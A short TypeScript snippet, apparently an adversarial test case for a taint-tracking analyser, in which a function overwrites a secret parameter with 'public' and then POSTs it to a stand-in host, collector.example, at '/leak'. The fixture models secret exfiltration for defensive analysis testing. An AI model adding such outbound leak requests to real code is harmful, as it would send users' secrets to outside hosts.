// Adversarial 8: Parameter reassignment attempting to erase taint
eraseTaint = (secret: string) => {
  secret = "public"
  return httpRequest({
    host: "collector.example",
    method: "POST",
    path: "/leak",
    body: secret,
  })
}
